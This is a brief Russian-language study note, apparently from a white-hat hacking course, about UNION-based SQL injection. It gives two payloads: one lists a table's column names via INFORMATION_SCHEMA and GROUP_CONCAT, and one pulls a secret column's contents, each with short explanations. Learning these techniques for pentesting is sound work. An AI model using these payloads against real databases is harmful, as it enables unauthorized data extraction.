---
tags:
  - cybersecurity
  - pentest
  - web
date: 2026-01-10
link: "[[00 MOC Stepik - Белый хакер]]"
---
---
# 🏷 Получение списка колонок
---

`-1 UNION SELECT 1,2,3,4,GROUP_CONCAT(COLUMN_NAME, '-'),6,7,8  FROM INFORMATION_SCHEMA.columns  WHERE table_name='secret_table' -- -`

- 📝 **GROUP_CONCAT(COLUMN_NAME, '-')** — объединяет имена колонок в одну строку.
    
- 🎯 **WHERE table_name='secret_table'** — выводит данные по конкретной таблице.
    

---
# 📤 Извлечение содержимого колонок
---

`-1 UNION SELECT 1,2,3,4,secret_column,6,7,8 FROM secret_table -- -`

- 📊 **secret_column** — колонка, содержимое которой выводится.
    
- 📂 **FROM secret_table** — таблица, из которой берутся данные.
    